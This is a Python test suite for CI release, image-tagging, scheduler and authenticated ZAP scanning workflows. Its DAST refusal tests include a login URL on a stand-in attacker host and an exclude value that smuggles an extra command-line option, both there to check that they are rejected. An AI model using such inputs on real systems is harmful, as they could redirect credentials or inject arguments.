        (repo.parent / 'prs.json').write_text(json.dumps(prs))
        gh = bin_dir / 'gh'
        gh.write_text(f"""#!/usr/bin/env python3
import json, sys
number = sys.argv[-1].rsplit('/', 1)[1]
print(json.dumps(json.load(open('{repo.parent / 'prs.json'}'))[number]))
""")
        gh.chmod(0o755)
        out, summary = repo.parent / 'out', repo.parent / 'summary'
        out.write_text('')
        sha = subprocess.run(['git', 'rev-parse', 'HEAD'], cwd=repo, check=True, capture_output=True, text=True).stdout.strip()
        env = dict(os.environ, PATH=f'{bin_dir}:{os.environ["PATH"]}', GH_REPO='lumina-w/x', RELEASE_SHA=sha,
                   BRANCH=branch, GITHUB_OUTPUT=str(out), GITHUB_STEP_SUMMARY=str(summary), RUNNER_TEMP=str(repo.parent))
        run = subprocess.run([sys.executable, '-c', self.compute_code()], cwd=repo, env=env, capture_output=True, text=True)
        values = dict(line.split('=', 1) for line in out.read_text().splitlines() if '=' in line)
        return run, values

    def git(self, repo, *args):
        env = dict(os.environ, GIT_AUTHOR_NAME='t', GIT_AUTHOR_EMAIL='t@t', GIT_COMMITTER_NAME='t', GIT_COMMITTER_EMAIL='t@t')
        return subprocess.run(['git', *args], cwd=repo, check=True, capture_output=True, text=True, env=env).stdout.strip()

    def test_stg_prerelease_then_main_release(self):
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp)
        repo = tmp / 'repo'
        repo.mkdir()
        self.git(repo, 'init', '-q', '-b', 'main')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'chore(config): init')
        self.git(repo, 'tag', 'v1.2.0')
        self.git(repo, 'switch', '-q', '-c', 'dev')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #10 from lumina-w/feature/a')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #11 from lumina-w/docs/b')
        prs = {
            '10': {'title': 'feat(api): add a', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'},
            '11': {'title': 'docs(docs): b', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'},
            '12': {'title': 'chore(deploy): promote stg to main', 'body': '', 'base': {'ref': 'main'}, 'merged_at': 'x'},
        }
        self.git(repo, 'switch', '-q', '-c', 'stg')
        run, out = self.run_compute(repo, 'stg', prs)
        self.assertEqual(run.returncode, 0, run.stderr + run.stdout)
        self.assertEqual((out['version'], out['prerelease']), ('v1.3.0-rc.1', 'true'))
        notes = Path(out['notes']).read_text()
        self.assertIn('### Added', notes)
        self.assertIn('- feat(api): add a (#10)', notes)
        self.git(repo, 'tag', 'v1.3.0-rc.1')
        run, out = self.run_compute(repo, 'stg', prs)
        self.assertEqual(out.get('version'), '', 'the same commit is not released twice')

        self.git(repo, 'switch', '-q', 'main')
        self.git(repo, 'merge', '-q', '--no-ff', 'stg', '-m', 'Merge pull request #12 from lumina-w/stg')
        run, out = self.run_compute(repo, 'main', prs)
        self.assertEqual(run.returncode, 0, run.stderr + run.stdout)
        self.assertEqual((out['version'], out['prerelease']), ('v1.3.0', 'false'))

    def test_main_refuses_changes_that_skipped_stg(self):
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp)
        repo = tmp / 'repo'
        repo.mkdir()
        self.git(repo, 'init', '-q', '-b', 'main')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'chore(config): init')
        self.git(repo, 'tag', 'v1.2.0')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #20 from lumina-w/fix/a')
        prs = {'20': {'title': 'fix(api): a', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'}}
        run, out = self.run_compute(repo, 'main', prs)
        self.assertNotEqual(run.returncode, 0)
        self.assertIn('without a pre-release on stg', run.stdout)
        self.assertNotIn('version', out)

    def test_permissions_and_triggers(self):
        doc = yaml.safe_load(self.workflow.read_text())
        self.assertEqual(doc['permissions'], {})
        self.assertEqual(doc['jobs']['release']['permissions'], {'contents': 'write', 'pull-requests': 'read'})
        self.assertIn("refs/heads/stg", doc['jobs']['release']['if'])
        self.assertIn('RELEASE_APP_PRIVATE_KEY', doc[True]['workflow_call']['secrets'])
        text = self.workflow.read_text()
        self.assertIn('--base dev', text)
        self.assertNotIn('${{ github.event', text)


class FlowReleaseMonorepoTests(unittest.TestCase):
    """shared-release-flow.yml with `components`: one version per component."""

    workflow = ROOT / '.github/workflows/shared-release-flow.yml'
    components = json.dumps([
        {'name': 'api', 'paths': ['api/'], 'version-file': 'api/pyproject.toml', 'changelog': 'api/CHANGELOG.md'},
        {'name': 'web', 'paths': ['web/'], 'version-file': 'web/package.json', 'changelog': 'web/CHANGELOG.md'},
        {'name': 'ui', 'paths': ['ui/'], 'version-file': 'ui/package.json'},
    ])

    def step_code(self, step_id):
        doc = yaml.safe_load(self.workflow.read_text())
        return next(s for s in doc['jobs']['release']['steps'] if s.get('id') == step_id)['run']

    def functions(self, step_id='compute'):
        code = {'__name__': 'release_flow'}
        exec(self.step_code(step_id), code)
        return code

    def git(self, repo, *args):
        env = dict(os.environ, GIT_AUTHOR_NAME='t', GIT_AUTHOR_EMAIL='t@t', GIT_COMMITTER_NAME='t', GIT_COMMITTER_EMAIL='t@t')
        return subprocess.run(['git', *args], cwd=repo, check=True, capture_output=True, text=True, env=env).stdout.strip()

    def run_compute(self, repo, branch, prs, files, manifest=''):
        bin_dir = repo.parent / 'bin'
        bin_dir.mkdir(exist_ok=True)
        (repo.parent / 'prs.json').write_text(json.dumps(prs))
        (repo.parent / 'files.json').write_text(json.dumps(files))
        gh = bin_dir / 'gh'
        gh.write_text(f"""#!/usr/bin/env python3
import json, sys
path = next(a for a in sys.argv[1:] if a.startswith('repos/'))
parts = path.split('/')
if parts[-1] == 'files':
    print('\\n'.join(json.load(open('{repo.parent / 'files.json'}'))[parts[-2]]))
else:
    pr = json.load(open('{repo.parent / 'prs.json'}')).get(parts[-1], 404)
    if isinstance(pr, int):
        sys.exit(f'gh: failed (HTTP {{pr}})')
    print(json.dumps(pr))
""")
        gh.chmod(0o755)
        out, summary = repo.parent / 'out', repo.parent / 'summary'
        out.write_text('')
        sha = self.git(repo, 'rev-parse', 'HEAD')
        env = dict(os.environ, PATH=f'{bin_dir}:{os.environ["PATH"]}', GH_REPO='lumina-w/x', RELEASE_SHA=sha,
                   BRANCH=branch, GITHUB_OUTPUT=str(out), GITHUB_STEP_SUMMARY=str(summary), RUNNER_TEMP=str(repo.parent),
                   COMPONENTS=self.components, PRODUCT_MANIFEST=manifest)
        run = subprocess.run([sys.executable, '-c', self.step_code('compute')], cwd=repo, env=env, capture_output=True, text=True)
        values = dict(line.split('=', 1) for line in out.read_text().splitlines() if '=' in line)
        releases = json.loads(Path(values['releases']).read_text()) if values.get('releases') else []
        return run, values, releases

    def new_repo(self):
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp)
        repo = tmp / 'repo'
        repo.mkdir()
        self.git(repo, 'init', '-q', '-b', 'main')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'chore(config): init')
        return repo

    def test_touches_and_component_parsing(self):
        f = self.functions()
        self.assertTrue(f['touches'](['api/apps/x.py'], ['api/']))
        self.assertTrue(f['touches'](['api/apps/x.py'], ['api']))
        self.assertFalse(f['touches'](['apiary/x.py', 'web/a.ts'], ['api/']))
        self.assertTrue(f['touches'](['pnpm-lock.yaml'], ['web/', 'pnpm-lock.yaml']))
        self.assertTrue(f['touches'](['anything'], []))
        parsed = f['parse_components'](self.components, 'CHANGELOG.md', 'package.json')
        self.assertEqual([c['prefix'] for c in parsed], ['api-v', 'web-v', 'ui-v'])
        self.assertEqual(parsed[2]['changelog'], 'ui/CHANGELOG.md')
        self.assertEqual(f['parse_components']('', 'CHANGELOG.md', 'package.json')[0]['prefix'], 'v')
        for bad in ('[]', '[{"name": "Api", "paths": ["api/"]}]', '[{"name": "api"}]',
                    '[{"name": "api", "paths": ["a/"]}, {"name": "api", "paths": ["b/"]}]'):
            with self.subTest(bad=bad), self.assertRaises(ValueError):
                f['parse_components'](bad, 'CHANGELOG.md', 'package.json')
        self.assertEqual(f['highest'](['v9.0.0', 'api-v1.2.0', 'api-v1.10.0', 'web-v3.0.0'], 'api-v'), (1, 10, 0))
        self.assertEqual(f['next_rc'](['api-v1.3.0-rc.1', 'web-v1.3.0-rc.4'], (1, 3, 0), 'api-v'), 2)

    def test_each_component_releases_from_its_own_paths(self):
        repo = self.new_repo()
        self.git(repo, 'tag', 'v4.0.0')
        self.git(repo, 'tag', 'api-v1.2.0')
        self.git(repo, 'tag', 'web-v1.0.0')
        self.git(repo, 'switch', '-q', '-c', 'dev')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #10 from lumina-w/feature/a')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #11 from lumina-w/fix/b')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #12 from lumina-w/docs/c')
        prs = {
            '10': {'title': 'feat(api): add a', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'},
            '11': {'title': 'fix(ui): b', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'},
            '12': {'title': 'docs(docs): c', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'},
            '13': {'title': 'chore(deploy): promote', 'body': '', 'base': {'ref': 'main'}, 'merged_at': 'x'},
        }
        files = {'10': ['api/apps/a.py'], '11': ['ui/src/b.tsx', 'web/src/c.tsx'], '12': ['README.md']}
        self.git(repo, 'switch', '-q', '-c', 'stg')
        run, out, releases = self.run_compute(repo, 'stg', prs, files)
        self.assertEqual(run.returncode, 0, run.stderr + run.stdout)
        tags = {r['component']: r['tag'] for r in releases}
        self.assertEqual(tags, {'api': 'api-v1.3.0-rc.1', 'web': 'web-v1.0.1-rc.1', 'ui': 'ui-v1.0.0-rc.1'})
        self.assertEqual(out['version'], 'api-v1.3.0-rc.1 web-v1.0.1-rc.1 ui-v1.0.0-rc.1')
        for tag in tags.values():
            self.git(repo, 'tag', tag)

        # A later promotion that only touches api gives no new pre-release to web or ui.
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #14 from lumina-w/fix/d')
        prs['14'] = {'title': 'fix(api): d', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'}
        files['14'] = ['api/apps/d.py']
        run, out, releases = self.run_compute(repo, 'stg', prs, files)
        self.assertEqual(run.returncode, 0, run.stderr + run.stdout)
        self.assertEqual([r['tag'] for r in releases], ['api-v1.3.0-rc.2'])
        self.git(repo, 'tag', 'api-v1.3.0-rc.2')

        self.git(repo, 'switch', '-q', 'main')
        self.git(repo, 'merge', '-q', '--no-ff', 'stg', '-m', 'Merge pull request #13 from lumina-w/stg')
        run, out, releases = self.run_compute(repo, 'main', prs, files)
        self.assertEqual(run.returncode, 0, run.stderr + run.stdout)
        self.assertEqual({r['component']: r['tag'] for r in releases},
                         {'api': 'api-v1.3.0', 'web': 'web-v1.0.1', 'ui': 'ui-v1.0.0'})
        self.assertTrue(all(not r['prerelease'] for r in releases))
        api = next(r for r in releases if r['component'] == 'api')
        self.assertIn('- feat(api): add a (#10)', api['notes'])
        self.assertNotIn('fix(ui)', api['notes'])

    def test_merge_commits_of_imported_repos_are_left_out(self):
        repo = self.new_repo()
        self.git(repo, 'switch', '-q', '-c', 'stg')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #96 from lumina-w/old-repo-branch')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #10 from lumina-w/feature/a')
        prs = {'10': {'title': 'feat(api): a', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'}}
        files = {'10': ['api/a.py']}
        run, out, releases = self.run_compute(repo, 'stg', prs, files)
        self.assertEqual(run.returncode, 0, run.stderr + run.stdout)
        self.assertEqual([r['tag'] for r in releases], ['api-v1.0.0-rc.1'])
        self.assertNotIn('#96', releases[0]['notes'])
        self.assertEqual(run.stdout.count('::warning::#96 '), 1)

        # Any other API failure still stops the release.
        run, out, releases = self.run_compute(repo, 'stg', dict(prs, **{'96': 502}), files)
        self.assertEqual(run.returncode, 1)
        self.assertIn('::error::Could not read PR #96', run.stdout)

    def test_manifest_is_no_component_change(self):
        repo = self.new_repo()
        self.git(repo, 'tag', 'docs-v1.0.0')
        self.git(repo, 'switch', '-q', '-c', 'stg')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #1 from lumina-w/fix/a')
        self.git(repo, 'tag', 'docs-v1.0.1-rc.1')
        self.git(repo, 'commit', '-q', '--allow-empty', '-m', 'Merge pull request #2 from lumina-w/chore/release-x')
        prs = {'1': {'title': 'fix(docs): a', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'},
               '2': {'title': 'chore(release): api-v1.0.0', 'body': '', 'base': {'ref': 'dev'}, 'merged_at': 'x'}}
        files = {'1': ['docs/src/a.md'], '2': ['docs/versions.json', 'api/CHANGELOG.md']}
        self.components = json.dumps([{'name': 'docs', 'paths': ['docs/']}])
        run, out, releases = self.run_compute(repo, 'stg', prs, files, manifest='docs/versions.json')
        self.assertEqual(run.returncode, 0, run.stderr + run.stdout)
        self.assertEqual(releases, [])
        run, out, releases = self.run_compute(repo, 'stg', prs, files)
        self.assertEqual([r['tag'] for r in releases], ['docs-v1.0.1-rc.2'])

    def test_files_step_writes_changelogs_versions_and_manifest(self):
        f = self.functions('files')
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp)
        pyproject = tmp / 'pyproject.toml'
        pyproject.write_text('[project]\nname = "okroot"\nversion = "0.3.0"\n\n[tool.ruff]\nversion = "keep"\n')
        f['write_version'](str(pyproject), '1.0.0')
        self.assertIn('[project]\nname = "okroot"\nversion = "1.0.0"\n', pyproject.read_text())
        self.assertIn('[tool.ruff]\nversion = "keep"', pyproject.read_text())
        bare = tmp / 'bare.toml'
        bare.write_text('[project]\nname = "x"\n')
        self.assertEqual(f['set_pyproject_version'](bare.read_text(), '1.2.3'), '[project]\nversion = "1.2.3"\nname = "x"\n')
        manifest = tmp / 'docs' / 'versions.json'
        f['update_manifest'](str(manifest), [{'component': 'api', 'version': '1.0.0', 'level': 'patch'},
                                             {'component': 'web', 'version': '1.0.0', 'level': 'minor'}])
        data = json.loads(manifest.read_text())
        self.assertEqual(data, {'components': {'api': '1.0.0', 'web': '1.0.0'}, 'version': '1.0.0'})
        f['update_manifest'](str(manifest), [{'component': 'ui', 'version': '1.1.0', 'level': 'minor'}])
        data = json.loads(manifest.read_text())
        self.assertEqual((data['version'], data['components']['ui'], data['components']['api']), ('1.1.0', '1.1.0', '1.0.0'))
        changelog = tmp / 'api' / 'CHANGELOG.md'
        f['write_changelog'](str(changelog), '1.0.0', '### Added\n\n- feat(api): a (#1)', '2026-12-11')
        self.assertEqual(changelog.read_text(), '# Changelog\n\n## 1.0.0 (2026-12-11)\n\n### Added\n\n- feat(api): a (#1)\n')

    def test_inputs_and_one_release_pr(self):
        doc = yaml.safe_load(self.workflow.read_text())
        inputs = doc[True]['workflow_call']['inputs']
        self.assertEqual((inputs['components']['default'], inputs['product-manifest']['default']), ('', ''))
        self.assertEqual(doc['concurrency']['group'], 'release-flow-${{ github.repository }}')
        self.assertEqual(self.workflow.read_text().count('gh pr create'), 1)


class WorkflowExpressionTests(unittest.TestCase):
    """Actions expressions have no arithmetic: GitHub rejects the whole file."""

    def test_no_arithmetic_in_expressions(self):
        offenders = []
        for path in sorted((ROOT / '.github/workflows').glob('*.yml')):
            for expr in re.findall(r'\$\{\{(.*?)\}\}', path.read_text()):
                bare = re.sub(r"'(?:[^']|'')*'", "''", expr)
                if re.search(r'\+|\s[-*/%]\s', bare):
                    offenders.append(f'{path.name}: ${{{{{expr}}}}}')
        self.assertEqual(offenders, [])

    def test_image_tags_timeout_is_an_input(self):
        doc = yaml.safe_load((ROOT / '.github/workflows/shared-release-image-tags.yml').read_text())
        self.assertEqual(doc['jobs']['tag']['timeout-minutes'], '${{ inputs.timeout-minutes }}')
        inputs = doc[True]['workflow_call']['inputs']
        self.assertGreater(inputs['timeout-minutes']['default'], inputs['wait-minutes']['default'])


class ReleaseImageTagsTests(unittest.TestCase):
    """shared-release-image-tags.yml: version tags on the staging digests."""

    workflow = ROOT / '.github/workflows/shared-release-image-tags.yml'

    def step(self, name):
        doc = yaml.safe_load(self.workflow.read_text())
        return next(s for s in doc['jobs']['tag']['steps'] if s.get('name') == name)

    def git(self, repo, *args):
        env = dict(os.environ, GIT_AUTHOR_NAME='t', GIT_AUTHOR_EMAIL='t@t', GIT_COMMITTER_NAME='t', GIT_COMMITTER_EMAIL='t@t')
        return subprocess.run(['git', *args], cwd=repo, check=True, capture_output=True, text=True, env=env).stdout.strip()

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.repo = self.tmp / 'repo'
        self.repo.mkdir()
        self.git(self.repo, 'init', '-q', '-b', 'stg')
        self.git(self.repo, 'commit', '-q', '--allow-empty', '-m', 'one')
        self.git(self.repo, 'tag', 'v1.3.0-rc.1')
        self.git(self.repo, 'commit', '-q', '--allow-empty', '-m', 'two')
        self.sha2 = self.git(self.repo, 'rev-parse', 'HEAD')
        self.git(self.repo, 'tag', 'v1.3.0-rc.2')
        self.git(self.repo, 'commit', '-q', '--allow-empty', '-m', 'merge on main')
        self.git(self.repo, 'tag', 'v1.3.0')
        bin_dir = self.tmp / 'bin'
        bin_dir.mkdir()
        # Stub docker: inspect answers from registry.json, create records.
        (bin_dir / 'docker').write_text(f"""#!/usr/bin/env python3
import json, sys
registry = json.load(open('{self.tmp / 'registry.json'}'))
args = sys.argv[1:]
if args[:3] == ['buildx', 'imagetools', 'inspect']:
    ref = args[3]
    if ref not in registry:
        sys.exit(1)
    print(json.dumps({{'digest': registry[ref]}}))
elif args[:3] == ['buildx', 'imagetools', 'create']:
    open('{self.tmp / 'created'}', 'a').write(' '.join(args[3:]) + '\\n')
""")
        (bin_dir / 'docker').chmod(0o755)
        (bin_dir / 'sleep').write_text('#!/bin/sh\nexit 0\n')
        (bin_dir / 'sleep').chmod(0o755)
        self.path = f'{bin_dir}:{os.environ["PATH"]}'

    def run_step(self, name, env):
        out = self.tmp / 'out'
        out.write_text('')
        full = dict(os.environ, PATH=self.path, GITHUB_OUTPUT=str(out), GITHUB_STEP_SUMMARY=str(self.tmp / 'summary'),
                    GITHUB_REPOSITORY='lumina-w/Repo', **env)
        run = subprocess.run(['bash', '-c', self.step(name)['run']], cwd=self.repo, env=full, capture_output=True, text=True)
        return run, dict(line.split('=', 1) for line in out.read_text().splitlines() if '=' in line)

    def test_release_finds_the_last_prerelease_commit(self):
        run, out = self.run_step('Find the staging commit', {'TAG': 'v1.3.0'})
        self.assertEqual(run.returncode, 0, run.stdout + run.stderr)
        self.assertEqual((out['kind'], out['sha']), ('release', self.sha2))
        run, out = self.run_step('Find the staging commit', {'TAG': 'v1.3.0-rc.2'})
        self.assertEqual((out['kind'], out['sha']), ('prerelease', self.sha2))
        run, _ = self.run_step('Find the staging commit', {'TAG': 'v2.0.0'})
        self.assertNotEqual(run.returncode, 0)
        run, _ = self.run_step('Find the staging commit', {'TAG': 'main'})
        self.assertNotEqual(run.returncode, 0)

    def test_component_tags_of_a_monorepo(self):
        self.git(self.repo, 'tag', 'api-v1.3.0-rc.1', self.sha2)
        self.git(self.repo, 'tag', 'api-v1.3.0')
        run, out = self.run_step('Find the staging commit', {'TAG': 'api-v1.3.0'})
        self.assertEqual(run.returncode, 0, run.stdout + run.stderr)
        self.assertEqual((out['kind'], out['sha']), ('release', self.sha2))
        run, out = self.run_step('Find the staging commit', {'TAG': 'api-v1.3.0-rc.1'})
        self.assertEqual((out['kind'], out['sha']), ('prerelease', self.sha2))
        run, _ = self.run_step('Find the staging commit', {'TAG': 'Api-v1.3.0'})
        self.assertNotEqual(run.returncode, 0)

    def tag(self, registry, kind='release', tag='v1.3.0', images=''):
        (self.tmp / 'registry.json').write_text(json.dumps(registry))
        return self.run_step('Add the version tag to each image', {
            'TAG': tag, 'IMAGES': images, 'PREFIX': 'stg', 'SHA': self.sha2, 'KIND': kind, 'WAIT_MINUTES': '0'})

    def test_tags_the_staging_digest(self):
        run, out = self.tag({f'ghcr.io/lumina-w/repo:stg-{self.sha2}': 'sha256:aaa'})
        self.assertEqual(run.returncode, 0, run.stdout + run.stderr)
        self.assertEqual((self.tmp / 'created').read_text(), '--tag ghcr.io/lumina-w/repo:v1.3.0 ghcr.io/lumina-w/repo@sha256:aaa\n')
        self.assertEqual(out['tagged'], 'ghcr.io/lumina-w/repo:v1.3.0')

    def test_several_images_and_an_existing_same_tag(self):
        registry = {f'ghcr.io/lumina-w/a:stg-{self.sha2}': 'sha256:a', f'ghcr.io/lumina-w/b:stg-{self.sha2}': 'sha256:b',
                    'ghcr.io/lumina-w/b:v1.3.0': 'sha256:b'}
        run, out = self.tag(registry, images='ghcr.io/lumina-w/a\n  ghcr.io/lumina-w/b  \n')
        self.assertEqual(run.returncode, 0, run.stdout + run.stderr)
        self.assertEqual((self.tmp / 'created').read_text(), '--tag ghcr.io/lumina-w/a:v1.3.0 ghcr.io/lumina-w/a@sha256:a\n')
        self.assertEqual(out['tagged'], 'ghcr.io/lumina-w/a:v1.3.0 ghcr.io/lumina-w/b:v1.3.0')

    def test_never_moves_a_version_tag(self):
        run, _ = self.tag({f'ghcr.io/lumina-w/repo:stg-{self.sha2}': 'sha256:new', 'ghcr.io/lumina-w/repo:v1.3.0': 'sha256:old'})
        self.assertNotEqual(run.returncode, 0)
        self.assertIn('never moved', run.stdout)
        self.assertFalse((self.tmp / 'created').exists())

    def test_missing_staging_image_fails(self):
        run, _ = self.tag({})
        self.assertNotEqual(run.returncode, 0)
        self.assertIn('does not exist', run.stdout)
        run, _ = self.tag({}, kind='prerelease', tag='v1.3.0-rc.2')
        self.assertNotEqual(run.returncode, 0)

    def test_rejects_tagged_image_names(self):
        run, _ = self.tag({}, images='ghcr.io/lumina-w/repo:latest')
        self.assertIn('without a tag or digest', run.stdout)
        run, _ = self.tag({}, images='docker.io/x/y')
        self.assertNotEqual(run.returncode, 0)

    def test_permissions(self):
        doc = yaml.safe_load(self.workflow.read_text())
        self.assertEqual(doc['permissions'], {})
        self.assertEqual(doc['jobs']['tag']['permissions'], {'contents': 'read', 'packages': 'write'})
        self.assertNotIn('${{ inputs', ''.join(s.get('run', '') for s in doc['jobs']['tag']['steps']))


class AuthenticatedDastTests(unittest.TestCase):
    """shared-dast-zap.yml: signing the test account in before the scan."""

    workflow = ROOT / '.github/workflows/shared-dast-zap.yml'

    # Replaces the network: build_opener returns an opener that answers the
    # login POST from response.json and records the request in request.json.
    FAKE = """
import http.cookiejar, io, json, os, urllib.request
answer = json.load(open(os.environ['FAKE_ANSWER']))
def build_opener(*handlers):
    jar = next((h.cookiejar for h in handlers if hasattr(h, 'cookiejar')), None)
    class Opener:
        def open(self, request, timeout=None):
            json.dump({'url': request.full_url, 'body': json.loads(request.data),
                       'headers': dict(request.header_items())}, open(os.environ['FAKE_REQUEST'], 'w'))
            if answer.get('status', 200) >= 400:
                raise urllib.error.HTTPError(request.full_url, answer['status'], 'no', {}, None)
            for name, value in answer.get('cookies', {}).items():
                jar.set_cookie(http.cookiejar.Cookie(0, name, value, None, False, 'app.example.co', False, False,
                                                     '/', False, True, None, False, None, None, {}))
            return io.BytesIO(json.dumps(answer.get('body', {})).encode())
    return Opener()
urllib.request.build_opener = build_opener
"""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        (self.tmp / 'sitecustomize.py').write_text(self.FAKE)
        doc = yaml.safe_load(self.workflow.read_text())
        self.inputs = (doc.get('on') or doc[True])['workflow_call']['inputs']
        step = next(s for s in doc['jobs']['zap']['steps'] if s.get('name') == 'Build ZAP options')
        self.assertEqual(step['shell'], 'python')
        (self.tmp / 'step.py').write_text(step['run'])
        # The step's env with each input at its default, as a caller that sets none.
        self.defaults = {}
        for name, value in step['env'].items():
            given = re.fullmatch(r'\$\{\{ inputs\.([a-z-]+) \}\}', value)
            if given and given.group(1).startswith('auth-'):
                self.defaults[name] = str(self.inputs[given.group(1)].get('default', ''))

    def run_step(self, answer=None, **env):
        (self.tmp / 'answer.json').write_text(json.dumps(answer or {}))
        github_env = self.tmp / 'github_env'
        github_env.write_text('')
        defaults = dict(self.defaults)
        full = dict(os.environ, PYTHONPATH=str(self.tmp), GITHUB_ENV=str(github_env),
                    FAKE_ANSWER=str(self.tmp / 'answer.json'), FAKE_REQUEST=str(self.tmp / 'request.json'),
                    TARGET='https://app.example.co/', **defaults)
        full.update(env)
        result = subprocess.run([sys.executable, str(self.tmp / 'step.py')], env=full, capture_output=True, text=True)
        values = {}
        lines = iter(github_env.read_text().splitlines())
        for line in lines:
            if line.startswith('ZAP_OPTIONS<<'):
                values['ZAP_OPTIONS'] = next(lines)
                next(lines)
            elif '=' in line:
                name, value = line.split('=', 1)
                values[name] = value
        return result, values

    def signed_in(self, answer, **env):
        env = {'LOGIN_URL': 'https://app.example.co/api/auth/login/', 'USERNAME': 'qa@example.co',
               'PASSWORD': 'secret', **env}
        return self.run_step(answer, **env)

    def test_unauthenticated_without_login_url(self):
        result, values = self.run_step()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(values['ZAP_OPTIONS'], '')
        self.assertNotIn('ZAP_AUTH_HEADER', values)
        self.assertIn('No DAST_BYPASS_HEADER', result.stdout)

    def test_bypass_header_still_goes_to_every_request(self):
        result, values = self.run_step(BYPASS='abc123')
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertIn('replacer.full_list(0).matchstr=X-Lumina-Security-Scan', values['ZAP_OPTIONS'])
        self.assertIn('replacer.full_list(0).replacement=abc123', values['ZAP_OPTIONS'])

    def test_json_token_becomes_the_auth_header(self):
        result, values = self.signed_in({'body': {'access': 'eyJ.abc-def_1'}}, BYPASS='abc123')
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(values['ZAP_AUTH_HEADER'], 'Authorization')
        self.assertEqual(values['ZAP_AUTH_HEADER_VALUE'], 'Bearer eyJ.abc-def_1')
        self.assertEqual(values['ZAP_AUTH_HEADER_SITE'], 'app.example.co')
        self.assertIn('::add-mask::eyJ.abc-def_1', result.stdout)
        self.assertIn('globalexcludeurl.url_list.url(0).regex=', values['ZAP_OPTIONS'])
        sent = json.loads((self.tmp / 'request.json').read_text())
        self.assertEqual(sent['body'], {'email': 'qa@example.co', 'password': 'secret'})
        self.assertEqual(sent['headers'].get('X-lumina-security-scan'), 'abc123')

    def test_nested_token_field_and_custom_fields(self):
        result, values = self.signed_in({'body': {'data': {'token': 't0k'}}}, TOKEN_FIELD='data.token',
                                        USERNAME_FIELD='username', AUTH_SCHEME='')
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(values['ZAP_AUTH_HEADER_VALUE'], 't0k')
        sent = json.loads((self.tmp / 'request.json').read_text())
        self.assertIn('username', sent['body'])

    def test_session_cookie(self):
        result, values = self.signed_in({'cookies': {'sessionid': 's3ss'}}, TOKEN_SOURCE='cookie',
                                        TOKEN_FIELD='sessionid')
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(values['ZAP_AUTH_HEADER'], 'Cookie')
        self.assertEqual(values['ZAP_AUTH_HEADER_VALUE'], 'sessionid=s3ss')

    def test_refusals(self):
        cases = [
            ({'LOGIN_URL': 'https://evil.example.org/login'}, {'body': {'access': 'x'}}, "on the target's host"),
            ({'LOGIN_URL': 'http://app.example.co/login'}, {'body': {'access': 'x'}}, "on the target's host"),
            ({'PASSWORD': ''}, {'body': {'access': 'x'}}, 'DAST_AUTH_PASSWORD'),
            ({}, {'status': 401}, 'sign-in answered 401'),
            ({}, {'body': {}}, "no token at 'access'"),
            ({}, {'body': {'access': 'a b'}}, 'cannot be passed to ZAP'),
            ({'TOKEN_SOURCE': 'header'}, {'body': {'access': 'x'}}, 'json or cookie'),
            ({'AUTH_HEADER': 'X Y'}, {'body': {'access': 'x'}}, 'auth-header must be'),
            ({'AUTH_EXCLUDE': ".*/logout' -x"}, {'body': {'access': 'x'}}, 'auth-exclude must not'),
        ]
        for env, answer, message in cases:
            with self.subTest(message=message):
                result, values = self.signed_in(answer, **env)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(message, result.stdout)
                self.assertNotIn('ZAP_AUTH_HEADER_VALUE', values)

    def test_secrets_reach_the_step_only_through_env(self):
        text = self.workflow.read_text()
        for name in ('DAST_AUTH_USERNAME', 'DAST_AUTH_PASSWORD'):
            self.assertEqual(text.count('${{ secrets.%s }}' % name), 1, name)
        self.assertEqual(text.count('cmd_options: ${{ env.ZAP_OPTIONS }}'), 2)


class SchedulerTests(unittest.TestCase):
    """schedulers/dispatch stands in for GitHub's schedule."""

    root = Path(__file__).resolve().parents[1]
    here = root / 'schedulers' / 'dispatch'

    def test_units_dispatch_existing_workflows_with_declared_inputs(self):
        for service in sorted((self.here / 'systemd').glob('*.service')):
            line = next(l for l in service.read_text().splitlines() if l.startswith('ExecStart='))
            command = line.split('=', 1)[1].split()
            self.assertEqual(command[0], '/opt/lumina-scheduler/dispatch.sh', service.name)
            workflow = yaml.safe_load((self.root / '.github' / 'workflows' / command[1]).read_text())
            dispatch = workflow[True]['workflow_dispatch'] or {}
            declared = set((dispatch.get('inputs') or {}).keys())
            for pair in command[2:]:
                self.assertIn(pair.split('=', 1)[0], declared, f'{service.name}: {pair}')
